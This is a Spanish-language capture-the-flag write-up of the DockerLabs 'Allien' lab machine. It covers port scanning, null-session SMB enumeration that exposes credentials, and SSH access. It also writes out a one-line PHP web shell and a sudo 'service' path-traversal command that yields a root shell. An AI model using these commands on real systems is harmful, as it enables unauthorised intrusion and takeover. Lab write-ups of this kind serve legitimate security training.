# Allien (DockerLabs) — Writeup

Dificultad: fácil

Esta máquina es el típico escenario donde te confías porque parece que no hay nada, pero en cuanto empiezas a escarbar en el SMB, todo se viene abajo. Es una de esas cajas que te recuerdan que si dejas puertas abiertas en la red local, cualquier despiste es una invitación a que alguien se cuele hasta la cocina.

IP de laboratorio: `172.17.0.2`

---

## Planteamiento

El ataque consiste en enumerar servicios SMB mal configurados para extraer credenciales, acceder vía SSH y terminar escalando privilegios mediante una mala gestión de permisos en binarios del sistema. Es un camino bastante lineal si no te pierdes en los detalles.

---

## Paso 0: desplegar el laboratorio

```bash
unzip allien.zip
sudo bash auto_deploy.sh allien.tar
```

---

## Paso 1: escaneo de puertos

```bash
sudo nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 172.17.0.2
```

El escaneo devuelve los sospechosos habituales: 22 (SSH), 80 (HTTP) y el combo 139/445 de SMB. Tener el puerto 445 abierto y expuesto suele ser la vía rápida en estos retos, así que ahí es donde voy a centrar mi energía.

---

## Paso 2: enumeración SMB

Lo primero es ver qué puedo sacar sin autenticarme. Uso `crackmapexec` para ver si hay sesiones nulas y luego intento listar los recursos compartidos.

```bash
cme smb 172.17.0.2 -u '' -p '' --shares
```

Efectivamente, hay acceso. Navegando por los recursos encuentro el usuario satriani7 y la contraseña 50cent. Con eso ya tengo un pie dentro, pero no es suficiente. Entro en el recurso backup24 y veo un archivo llamado credentials.txt. Bingo, ahí está la clave del usuario administrador.

---

## Paso 3: acceso inicial y escalada

Con la contraseña de administrador, entro por SSH. Una vez dentro, veo que el directorio /var/www/html es escribible. Esto es un error de bulto, así que planto una web shell en PHP para moverme como www-data.

```bash
echo '<?php system($_GET["cmd"]); ?>' > /var/www/html/shell.php
```

Ahora toca el post-explotación. Reviso los privilegios del usuario con `sudo -l` y veo que puedo ejecutar `/usr/sbin/service` como root sin contraseña. Ese binario es un viejo conocido; si lo invocas con una ruta relativa, puedes saltarte las restricciones y ejecutar un bash.

```bash
sudo /usr/sbin/service ../../bin/bash
```

Con este comando, el sistema lanza una shell con privilegios de root porque el binario no gestiona bien la ruta. Ya soy el dueño de la máquina.

---

## Conclusión

La lección aquí es sencilla: nunca dejes directorios web con permisos de escritura para usuarios sin privilegios ni configures permisos Sudo NOPASSWD de forma tan descuidada. Es el tipo de fallo que en un entorno real permite a un atacante pasar de un simple acceso web a tomar el control total del servidor en un par de minutos.

Si vas a gestionar servicios, al menos asegúrate de que el binario que ejecutas no tenga formas tan fáciles de ser manipulado. Me ha sorprendido lo rápido que se ha caído todo solo con mirar la configuración de Sudo, así que vigila bien quién puede ejecutar qué.

---

Basado en el writeup de PedroM1104: https://github.com/PedroMontoya11/Laboratorios-CTF/blob/main/Dockerlabs/M%C3%A1quina%20Allien.md
